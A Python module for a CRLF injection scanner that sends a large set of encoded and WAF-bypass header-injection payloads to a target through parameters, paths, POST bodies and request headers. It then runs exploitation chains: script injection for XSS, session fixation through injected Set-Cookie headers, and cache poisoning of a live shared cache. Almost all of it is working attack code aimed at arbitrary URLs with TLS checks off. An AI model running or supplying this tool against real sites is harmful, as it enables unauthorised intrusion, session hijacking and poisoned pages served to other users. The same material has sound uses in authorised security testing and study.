"""
CRLF Injection Scanner v2.0 — Exploitation Depth Parity

Detects:
1. HTTP header injection via CRLF (%0d%0a)
2. Response splitting
3. Header reflection in response
4. Set-Cookie injection
5. XSS via CRLF (injecting Content-Type or body)
6. Encoding bypasses (double encode, unicode, UTF-16, %0a-only)
7. POST body CRLF injection
8. Location header reflection
9. WAF-specific bypass payloads
10. v2.0: XSS-via-CRLF chain (script injection via header split)
11. v2.0: Session fixation (Set-Cookie session=attacker)
12. v2.0: Cache poisoning PoC (X-Cache / Age header analysis)
13. v2.0: Severity classification

Integrates with: main_v3 pipeline
"""

import re
import asyncio
import aiohttp
from typing import Dict, List, Optional
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qs, urlunparse, quote
from loguru import logger

# Unique canary for detection (random-looking, won't appear naturally)
_CANARY = "MdCrlf7x9q"

@dataclass
class CRLFResult:
    url: str
    parameter: str
    vulnerable: bool = False
    crlf_type: str = ""          # header_inject, response_split, cookie_inject, location_reflect
    payload_used: str = ""
    evidence: str = ""           # Injected header found in response
    injected_header: str = ""    # The header that was injected
    confidence: float = 0.0
    severity: str = "high"
    xss_confirmed: bool = False
    session_fixation: bool = False
    cache_poisoned: bool = False


# ──────────────────────────────────────────────────────────────
# CRLF payloads — inject a custom header "X-CRLF: <canary>"
# NOTE: aiohttp normalizes raw \r\n bytes in URLs, so only
#       percent-encoded forms actually reach the server.
# ──────────────────────────────────────────────────────────────
CRLF_PAYLOADS: List[tuple] = [
    # ── Standard CRLF (CR+LF) ─────────────────────
    (f"%0d%0aX-CRLF:%20{_CANARY}", "url_encoded"),
    (f"%0d%0aX-CRLF:{_CANARY}", "url_encoded_nospace"),

    # ── LF-only (some servers accept LF without CR) ──
    (f"%0aX-CRLF:%20{_CANARY}", "lf_only"),
    (f"%0aX-CRLF:{_CANARY}", "lf_only_nospace"),

    # ── CR-only ────────────────────────────────────
    (f"%0dX-CRLF:%20{_CANARY}", "cr_only"),

    # ── Double URL encoding ─────────────────────────
    (f"%250d%250aX-CRLF:%20{_CANARY}", "double_encoded"),
    (f"%250aX-CRLF:%20{_CANARY}", "double_encoded_lf"),

    # ── Triple URL encoding ─────────────────────────
    (f"%25250d%25250aX-CRLF:%20{_CANARY}", "triple_encoded"),

    # ── Unicode / UTF-8 multi-byte CRLF variants ───
    (f"%E5%98%8A%E5%98%8DX-CRLF:%20{_CANARY}", "unicode_utf8"),
    (f"%c4%8d%c4%8aX-CRLF:%20{_CANARY}", "unicode_c4"),

    # ── UTF-16 encoded CR+LF ──────────────────────
    (f"%u000d%u000aX-CRLF:%20{_CANARY}", "utf16_crlf"),
    (f"%u000aX-CRLF:%20{_CANARY}", "utf16_lf"),

    # ── Space / tab prefix (WAF bypass) ────────────
    (f"%0d%0a%20X-CRLF:%20{_CANARY}", "space_prefix"),
    (f"%0d%0a%09X-CRLF:%20{_CANARY}", "tab_prefix"),

    # ── Null byte + CRLF ──────────────────────────
    (f"%00%0d%0aX-CRLF:%20{_CANARY}", "null_crlf"),
    (f"%00%0aX-CRLF:%20{_CANARY}", "null_lf"),

    # ── Backspace / vertical tab / form feed ──────
    (f"%08%0d%0aX-CRLF:%20{_CANARY}", "backspace_crlf"),
    (f"%0b%0aX-CRLF:%20{_CANARY}", "vtab_lf"),
    (f"%0c%0aX-CRLF:%20{_CANARY}", "formfeed_lf"),

    # ── Set-Cookie injection ───────────────────────
    (f"%0d%0aSet-Cookie:%20{_CANARY}=1", "cookie_inject"),
    (f"%0aSet-Cookie:%20{_CANARY}=1", "cookie_inject_lf"),
    (f"%250d%250aSet-Cookie:%20{_CANARY}=1", "cookie_inject_dbl"),

    # ── Response splitting (full body injection) ──
    (f"%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<crlf>{_CANARY}</crlf>",
     "response_split"),
    (f"%0aContent-Type:%20text/html%0a%0a<crlf>{_CANARY}</crlf>",
     "response_split_lf"),

    # ── Location header injection ─────────────────
    (f"%0d%0aLocation:%20https://crlf.{_CANARY}.test/", "location_inject"),
    (f"%0aLocation:%20https://crlf.{_CANARY}.test/", "location_inject_lf"),

    # ── Chunked-encoding header injection (WAF bypass) ──
    (f"%0d%0aTransfer-Encoding:%20chunked%0d%0a%0d%0a0%0d%0a%0d%0aX-CRLF:%20{_CANARY}",
     "chunked_bypass"),

    # ── Response queue poisoning (inject full second HTTP response) ──
    (f"%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<rqp>{_CANARY}</rqp>",
     "response_queue_poison"),
    (f"%0a%0aHTTP/1.1%20200%20OK%0aContent-Type:%20text/html%0a%0a<rqp>{_CANARY}</rqp>",
     "response_queue_poison_lf"),

    # ── Hop-by-hop header abuse ──
    (f"%0d%0aConnection:%20X-CRLF-Header%0d%0aX-CRLF:%20{_CANARY}",
     "hop_by_hop"),
]


class CRLFScanner:
    """CRLF Injection detection engine v2.0."""

    def __init__(self, config=None):
        self.timeout = 10
        self.max_params = 6
        self._semaphore = asyncio.Semaphore(8)
        self._max_body_read = 50_000  # 50 KB body read limit

    async def scan(
        self, url: str, session: aiohttp.ClientSession, waf_name: Optional[str] = None,
    ) -> List[CRLFResult]:
        """Test URL parameters for CRLF injection."""
        results: List[CRLFResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            # Test path-based and POST body CRLF even with no query params
            path_result = await self._test_path_crlf(url, session)
            if path_result:
                results.append(path_result)
            post_results = await self._test_post_body_crlf(url, session)
            results.extend(post_results)
            return results

        logger.debug(f"[CRLF] Testing {len(params)} params on {url[:60]}")

        for pname in list(params.keys())[:self.max_params]:
            for payload, ptype in CRLF_PAYLOADS:
                result = await self._test_crlf(url, pname, params, payload, ptype, session)
                if result:
                    results.append(result)
                    break  # Found for this param, move on

        # Also test path injection
        path_result = await self._test_path_crlf(url, session)
        if path_result:
            results.append(path_result)

        # POST body CRLF
        post_results = await self._test_post_body_crlf(url, session)
        results.extend(post_results)

        # Header-based CRLF (Referer, X-Forwarded-For, Cookie)
        hdr_results = await self._test_header_crlf(url, session)
        results.extend(hdr_results)

        # v2.0: Exploitation chains on confirmed CRLF results
        if results:
            first_hit = results[0]
            # XSS-via-CRLF chain
            xss_result = await self.verify_xss_via_crlf(url, session, first_hit)
            if xss_result:
                results.append(xss_result)
            # Session fixation chain
            fixation_result = await self.verify_session_fixation(url, session, first_hit)
            if fixation_result:
                results.append(fixation_result)
            # Cache poisoning chain
            cache_result = await self.verify_cache_poisoning(url, session, first_hit)
            if cache_result:
                results.append(cache_result)

        # v2.0: Classify severity on all results
        for r in results:
            r.severity = self.classify_severity(r)

        if results:
            logger.info(f"[CRLF] Found {len(results)} CRLF issues on {url[:60]}")

        return results

    # ── Parameter-based CRLF ─────────────────────────────────

    async def _test_crlf(
        self, url: str, param: str, params: Dict,
        payload: str, ptype: str, session: aiohttp.ClientSession,
    ) -> Optional[CRLFResult]:
        """Test a single CRLF payload on a query parameter."""
        async with self._semaphore:
            try:
                test_url = self._inject_param(url, param, params, f"test{payload}")

                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=False,
                ) as resp:
                    return self._analyze_response(url, param, payload, ptype, resp,
                                                  await self._safe_read_body(resp))
            except Exception as e:
                logger.debug(f"[CRLF] Test error: {e}")
        return None

    # ── Path-based CRLF ──────────────────────────────────────

    async def _test_path_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[CRLFResult]:
        """Test CRLF injection in the URL path segment."""
        parsed = urlparse(url)

        # Test subset of payloads (standard + LF-only + double-encoded)
        for payload, ptype in CRLF_PAYLOADS[:7]:
            async with self._semaphore:
                try:
                    crlf_path = parsed.path.rstrip('/') + '/' + f"test{payload}"
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, crlf_path,
                        '', parsed.query, '',
                    ))

                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        result = self._analyze_response(
                            url, "[path]", f"path/{payload}", ptype, resp,
                            await self._safe_read_body(resp),
                        )
                        if result:
                            return result
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
        return None

    # ── POST body CRLF ───────────────────────────────────────

    async def _test_post_body_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[CRLFResult]:
        """Test CRLF injection via POST body parameters."""
        results: List[CRLFResult] = []

        post_payloads = [
            (f"param=test%0d%0aX-CRLF:%20{_CANARY}",
             "application/x-www-form-urlencoded", "post_urlencoded"),
            (f"param=test%0aX-CRLF:%20{_CANARY}",
             "application/x-www-form-urlencoded", "post_lf_only"),
            ('{"param":"test\\r\\nX-CRLF: ' + _CANARY + '"}',
             "application/json", "post_json"),
        ]

        for body, ct, ptype in post_payloads:
            async with self._semaphore:
                try:
                    async with session.post(
                        url, data=body, ssl=False,
                        headers={"Content-Type": ct},
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        result = self._analyze_response(
                            url, "[POST body]", body[:80], ptype, resp,
                            await self._safe_read_body(resp),
                        )
                        if result:
                            results.append(result)
                            break  # One hit per URL
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

        return results

    # ── Header-based CRLF ────────────────────────────────────

    async def _test_header_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[CRLFResult]:
        """Test CRLF injection via request headers that backends may reflect.

        Targets: Referer, X-Forwarded-For, X-Custom-Header, Cookie value.
        Some reverse proxies / apps reflect these into response headers.
        """
        results: List[CRLFResult] = []
        crlf_seqs = [
            ("%0d%0a", "crlf"),
            ("%0a", "lf"),
            ("%250d%250a", "dbl"),
        ]

        header_vectors = [
            ("Referer", f"https://example.com/page"),
            ("X-Forwarded-For", "127.0.0.1"),
            ("X-Forwarded-Host", "example.com"),
            ("X-Custom-Header", "test"),
            ("Cookie", "session=abc"),
            ("X-Original-URL", "/test"),
        ]

        for hdr_name, base_val in header_vectors:
            for seq, seq_label in crlf_seqs:
                async with self._semaphore:
                    try:
                        inject_val = f"{base_val}{seq}X-CRLF:%20{_CANARY}"
                        headers = {hdr_name: inject_val}
                        async with session.get(
                            url, headers=headers, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                            allow_redirects=False,
                        ) as resp:
                            result = self._analyze_response(
                                url, f"[header:{hdr_name}]",
                                f"{hdr_name}: {inject_val[:80]}",
                                f"hdr_{seq_label}", resp,
                                await self._safe_read_body(resp),
                            )
                            if result:
                                results.append(result)
                                break  # One hit per header, move on
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        continue
            if results:
                break  # Found a header CRLF, stop testing others

        return results

    # ── Unified response analysis ────────────────────────────

    def _analyze_response(
        self, url: str, param: str, payload: str, ptype: str,
        resp: aiohttp.ClientResponse, body: str,
    ) -> Optional[CRLFResult]:
        """Centralized CRLF detection: checks headers, cookies, body, Location."""

        # 1) Custom header reflection  (X-CRLF: <canary>)
        crlf_hdr = resp.headers.get("X-CRLF", "")
        if _CANARY in crlf_hdr:
            return CRLFResult(
                url=url, parameter=param, vulnerable=True,
                crlf_type="header_inject",
                payload_used=payload,
                evidence=f"Injected header reflected: X-CRLF: {crlf_hdr}",
                injected_header=f"X-CRLF: {_CANARY}",
                confidence=0.95, severity="high",
            )

        # 2) Set-Cookie injection
        if "cookie_inject" in ptype:
            for sc in resp.headers.getall("Set-Cookie", []):
                if f"{_CANARY}=1" in sc:
                    return CRLFResult(
                        url=url, parameter=param, vulnerable=True,
                        crlf_type="cookie_inject",
                        payload_used=payload,
                        evidence=f"Cookie injected: {sc}",
                        injected_header=f"Set-Cookie: {_CANARY}=1",
                        confidence=0.95, severity="critical",
                    )

        # 3) Response splitting — canary tag in body
        if "response_split" in ptype and body:
            if f"<crlf>{_CANARY}</crlf>" in body:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="response_split",
                    payload_used=payload,
                    evidence="Response splitting: body injected via CRLF",
                    injected_header="Content-Type + body",
                    confidence=0.95, severity="critical",
                )

        # 4) Location header injection
        if "location_inject" in ptype:
            location = resp.headers.get("Location", "")
            if _CANARY in location:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="location_inject",
                    payload_used=payload,
                    evidence=f"Location header injected: {location[:120]}",
                    injected_header=f"Location: https://crlf.{_CANARY}.test/",
                    confidence=0.95, severity="critical",
                )

        # 5) Transfer-Encoding / chunked injection
        if "chunked" in ptype:
            te = resp.headers.get("Transfer-Encoding", "")
            if "chunked" in te.lower():
                crlf_hdr2 = resp.headers.get("X-CRLF", "")
                if _CANARY in crlf_hdr2:
                    return CRLFResult(
                        url=url, parameter=param, vulnerable=True,
                        crlf_type="header_inject_chunked",
                        payload_used=payload,
                        evidence="Header injected via chunked TE bypass",
                        injected_header=f"X-CRLF: {_CANARY}",
                        confidence=0.90, severity="critical",
                    )

        # 6) Response queue poisoning — canary in second response body
        if "response_queue_poison" in ptype and body:
            if f"<rqp>{_CANARY}</rqp>" in body:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="response_queue_poison",
                    payload_used=payload,
                    evidence="HTTP response queue poisoning via CRLF — full second response injected",
                    injected_header="HTTP/1.1 200 OK + body",
                    confidence=0.95, severity="critical",
                )

        # 7) Generic reflection — canary appears in any response header value
        for hdr_name, hdr_val in resp.headers.items():
            if _CANARY in hdr_val and hdr_name.lower() not in ("x-crlf",):
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="header_reflect",
                    payload_used=payload,
                    evidence=f"Canary reflected in header: {hdr_name}: {hdr_val[:100]}",
                    injected_header=f"{hdr_name}: {hdr_val[:60]}",
                    confidence=0.85, severity="high",
                )

        return None

    # ── Helpers ───────────────────────────────────────────────

    async def _safe_read_body(self, resp: aiohttp.ClientResponse) -> str:
        """Read body with size limit to avoid OOM on large responses."""
        try:
            raw = await resp.content.read(self._max_body_read)
            return raw.decode("utf-8", errors="replace")
        except Exception:
            return ""

    def _inject_param(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with injected parameter value without double-encoding payloads."""
        parsed = urlparse(url)
        parts = []
        for k, v in params.items():
            if k == param:
                # Don't re-encode — payload already contains %xx sequences
                parts.append(f"{quote(k, safe='')}={value}")
            else:
                val = v[0] if isinstance(v, list) else v
                parts.append(f"{quote(k, safe='')}={quote(str(val), safe='')}")
        new_query = '&'.join(parts)
        return urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment,
        ))

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: XSS-VIA-CRLF CHAIN
    # ═══════════════════════════════════════════════════════════════

    async def verify_xss_via_crlf(
        self, url: str, session: aiohttp.ClientSession,
        base_result: 'CRLFResult',
    ) -> Optional['CRLFResult']:
        """Escalate confirmed CRLF to XSS by injecting <script> tag via header split.

        Takes a confirmed CRLF result and attempts to inject a full HTML body
        with JavaScript via response splitting.
        """
        _XSS_MARKER = "MdXssProof7x9q"
        xss_payloads = [
            # Inject Content-Type + script body via CRLF
            f"%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>document.write('{_XSS_MARKER}')</script>",
            f"%0aContent-Type:%20text/html%0a%0a<script>document.write('{_XSS_MARKER}')</script>",
            # Inject directly into existing HTML body
            f"%0d%0a%0d%0a<img%20src=x%20onerror=document.title='{_XSS_MARKER}'>",
            # Double-encoded variant
            f"%250d%250aContent-Type:%20text/html%250d%250a%250d%250a<script>document.write('{_XSS_MARKER}')</script>",
        ]

        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        param = base_result.parameter
        if param.startswith("["):
            param = None  # path/header injection, use path

        for xss_payload in xss_payloads:
            async with self._semaphore:
                try:
                    if param and params:
                        test_url = self._inject_param(url, param, params, f"test{xss_payload}")
                    else:
                        crlf_path = parsed.path.rstrip('/') + '/' + f"test{xss_payload}"
                        test_url = urlunparse((
                            parsed.scheme, parsed.netloc, crlf_path,
                            '', parsed.query, '',
                        ))

                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        body = await self._safe_read_body(resp)
                        if _XSS_MARKER in body:
                            return CRLFResult(
                                url=url, parameter=base_result.parameter,
                                vulnerable=True,
                                crlf_type="xss_via_crlf",
                                payload_used=xss_payload[:120],
                                evidence=f"XSS confirmed: {_XSS_MARKER} rendered in response body",
                                injected_header="Content-Type: text/html + <script>",
                                confidence=0.95, severity="critical",
                                xss_confirmed=True,
                            )
                        # Also check if script tag appears in response even without marker execution
                        if "<script>" in body and _XSS_MARKER in body:
                            return CRLFResult(
                                url=url, parameter=base_result.parameter,
                                vulnerable=True,
                                crlf_type="xss_via_crlf",
                                payload_used=xss_payload[:120],
                                evidence="Script tag injected via CRLF response splitting",
                                injected_header="<script> via CRLF",
                                confidence=0.90, severity="critical",
                                xss_confirmed=True,
                            )
                except Exception as e:
                    logger.debug(f"[CRLF] XSS chain error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SESSION FIXATION VIA CRLF
    # ═══════════════════════════════════════════════════════════════

    async def verify_session_fixation(
        self, url: str, session: aiohttp.ClientSession,
        base_result: 'CRLFResult',
    ) -> Optional['CRLFResult']:
        """Attempt session fixation via CRLF Set-Cookie injection.

        Injects a Set-Cookie header with a known session value and
        verifies the cookie is actually set in the response.
        """
        _FIXATION_VALUE = "madydork_fixated_session_7x9q"
        fixation_payloads = [
            (f"%0d%0aSet-Cookie:%20session={_FIXATION_VALUE};%20Path=/;%20HttpOnly", "crlf"),
            (f"%0aSet-Cookie:%20session={_FIXATION_VALUE};%20Path=/;%20HttpOnly", "lf"),
            (f"%0d%0aSet-Cookie:%20PHPSESSID={_FIXATION_VALUE};%20Path=/", "php_crlf"),
            (f"%0d%0aSet-Cookie:%20JSESSIONID={_FIXATION_VALUE};%20Path=/", "java_crlf"),
            (f"%250d%250aSet-Cookie:%20session={_FIXATION_VALUE};%20Path=/", "dbl_crlf"),
        ]

        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        param = base_result.parameter
        if param.startswith("["):
            param = None

        for payload, enc_type in fixation_payloads:
            async with self._semaphore:
                try:
                    if param and params:
                        test_url = self._inject_param(url, param, params, f"test{payload}")
                    else:
                        crlf_path = parsed.path.rstrip('/') + '/' + f"test{payload}"
                        test_url = urlunparse((
                            parsed.scheme, parsed.netloc, crlf_path,
                            '', parsed.query, '',
                        ))

                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        for sc in resp.headers.getall("Set-Cookie", []):
                            if _FIXATION_VALUE in sc:
                                return CRLFResult(
                                    url=url, parameter=base_result.parameter,
                                    vulnerable=True,
                                    crlf_type="session_fixation",
                                    payload_used=payload[:120],
                                    evidence=f"Session fixation confirmed: Set-Cookie: {sc[:100]}",
                                    injected_header=f"Set-Cookie: session={_FIXATION_VALUE}",
                                    confidence=0.95, severity="critical",
                                    session_fixation=True,
                                )
                except Exception as e:
                    logger.debug(f"[CRLF] Session fixation test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: CACHE POISONING PoC
    # ═══════════════════════════════════════════════════════════════

    async def verify_cache_poisoning(
        self, url: str, session: aiohttp.ClientSession,
        base_result: 'CRLFResult',
    ) -> Optional['CRLFResult']:
        """Test if CRLF injection can poison the HTTP cache.

        Checks for caching headers (X-Cache, Age, Cache-Control) and
        attempts to inject a poisoned response that would be cached.
        """
        _POISON_MARKER = "MdCachePoison7x9q"

        # Step 1: Check if URL is cacheable
        async with self._semaphore:
            try:
                async with session.get(
                    url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=False,
                ) as resp:
                    cache_control = resp.headers.get("Cache-Control", "")
                    x_cache = resp.headers.get("X-Cache", "")
                    age = resp.headers.get("Age", "")
                    cdn_cache = resp.headers.get("CF-Cache-Status", "") or \
                                resp.headers.get("X-CDN-Cache", "") or \
                                resp.headers.get("X-Varnish", "")

                    is_cacheable = (
                        "HIT" in x_cache.upper() or
                        "HIT" in cdn_cache.upper() or
                        age.isdigit() or
                        ("public" in cache_control.lower() and "no-store" not in cache_control.lower())
                    )

                    if not is_cacheable:
                        return None
            except Exception:
                return None

        # Step 2: Attempt CRLF injection with poisoned response
        poison_payloads = [
            f"%0d%0aX-Poisoned:%20{_POISON_MARKER}",
            f"%0aX-Poisoned:%20{_POISON_MARKER}",
            f"%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<poison>{_POISON_MARKER}</poison>",
        ]

        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        param = base_result.parameter
        if param.startswith("["):
            param = None

        for poison_payload in poison_payloads:
            async with self._semaphore:
                try:
                    if param and params:
                        test_url = self._inject_param(url, param, params, f"test{poison_payload}")
                    else:
                        crlf_path = parsed.path.rstrip('/') + '/' + f"test{poison_payload}"
                        test_url = urlunparse((
                            parsed.scheme, parsed.netloc, crlf_path,
                            '', parsed.query, '',
                        ))

                    # Send the poisoning request
                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        poison_header = resp.headers.get("X-Poisoned", "")
                        body = await self._safe_read_body(resp)

                        injected = _POISON_MARKER in poison_header or \
                                   f"<poison>{_POISON_MARKER}</poison>" in body

                        if not injected:
                            continue

                    # Step 3: Re-request the CLEAN URL and see if poisoned response is cached
                    await asyncio.sleep(0.5)
                    async with session.get(
                        url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp2:
                        poison_header2 = resp2.headers.get("X-Poisoned", "")
                        body2 = await self._safe_read_body(resp2)

                        if _POISON_MARKER in poison_header2 or \
                           f"<poison>{_POISON_MARKER}</poison>" in body2:
                            return CRLFResult(
                                url=url, parameter=base_result.parameter,
                                vulnerable=True,
                                crlf_type="cache_poisoning",
                                payload_used=poison_payload[:120],
                                evidence="Cache poisoning confirmed: poisoned response served to clean URL",
                                injected_header=f"X-Poisoned: {_POISON_MARKER}",
                                confidence=0.95, severity="critical",
                                cache_poisoned=True,
                            )
                except Exception as e:
                    logger.debug(f"[CRLF] Cache poisoning test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: SEVERITY CLASSIFICATION
    # ═══════════════════════════════════════════════════════════════

    @staticmethod
    def classify_severity(result: 'CRLFResult') -> str:
        """Classify CRLF severity based on impact chain."""
        if result.xss_confirmed or result.cache_poisoned:
            return "critical"
        if result.session_fixation:
            return "critical"
        ctype = result.crlf_type.lower()
        if "response_split" in ctype or "response_queue_poison" in ctype:
            return "critical"
        if "cookie_inject" in ctype or "location_inject" in ctype:
            return "high"
        if "header_inject" in ctype:
            return "high"
        if "header_reflect" in ctype:
            return "medium"
        return "medium"
